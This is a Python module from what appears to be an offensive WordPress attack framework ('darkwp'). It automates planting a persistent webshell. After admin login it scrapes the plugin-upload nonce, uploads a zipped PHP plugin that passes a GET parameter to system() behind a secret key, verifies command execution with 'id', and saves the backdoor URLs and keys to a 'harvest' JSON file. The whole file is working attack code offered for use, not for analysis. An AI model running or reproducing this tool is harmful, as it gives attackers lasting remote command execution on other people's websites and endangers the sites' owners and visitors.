# agents/tier16.py — WP admin plugin upload backdoor
import sys, re, io, zipfile, random, string, os, json
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

def _rand(n=6):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


class WPPluginBackdoorAgent(Agent):
    name = "WPPluginBackdoorAgent"
    def followup(self, bus, http):
        if bus.data.get("_wp_plugin_backdoor_done"): return
        bus.data["_wp_plugin_backdoor_done"] = True
        if not bus.data.get("authenticated"): return
        if not bus.data.get("wp"): return
        base = (bus.target or "").split("?")[0].split("#")[0].rstrip("/")
        try:
            r = http.request(base + "/wp-admin/plugin-install.php?tab=upload", timeout=15)
            if not r or r.status_code != 200: return
            m = re.search(r'name="_wpnonce"[^>]*value="([^"]+)"', r.text or "")
            if not m: m = re.search(r'value="([^"]+)"[^>]*name="_wpnonce"', r.text or "")
            if not m: return
            nonce = m.group(1)
            slug = "dwp_" + _rand(6); key = _rand(10)
            php = "<?php\n/* Plugin Name: DWP %s */\nif(isset($_GET['k'])&&$_GET['k']==='%s'){echo 'DWP_OK';system($_GET['c']);}\n?>\n" % (slug, key)
            buf = io.BytesIO()
            z = zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED)
            z.writestr(slug + "/" + slug + ".php", php)
            z.close()
            zbytes = buf.getvalue()
            rr = http.request(base + "/wp-admin/update.php?action=upload-plugin", "POST",
                              data={"_wpnonce": nonce, "_wp_http_referer": "/wp-admin/plugin-install.php?tab=upload", "install-plugin-submit": "Install Now"},
                              files={"pluginzip": (slug + ".zip", zbytes, "application/zip")},
                              timeout=30, allow_redirects=True)
            full = base + "/wp-content/plugins/" + slug + "/" + slug + ".php"
            out = http.request(full + "?k=" + key + "&c=id", timeout=15)
            if out and "DWP_OK" in (out.text or ""):
                bd = bus.data.setdefault("backdoors", [])
                bd.append({"type": "wp_plugin", "url": full, "key": key, "slug": slug})
                bus.add_finding("WP plugin webshell (kalici)", "Critical", full,
                    detail="?k=%s&c=<cmd>" % key, evidence=(out.text or "")[:200],
                    exploited=True, confidence="kesin", how="wp plugin upload",
                    category="Backdoor", verification=["upload", "exec_output"])
                try:
                    hp = "harvest_backdoors_%s.json" % (bus.host.replace(":", "_") if getattr(bus, "host", None) else "target")
                    with open(hp, "w", encoding="utf-8") as fh:
                        json.dump(bd, fh, ensure_ascii=False, indent=2)
                    try: os.chmod(hp, 0o600)
                    except Exception: pass
                except Exception: pass
        except Exception:
            pass
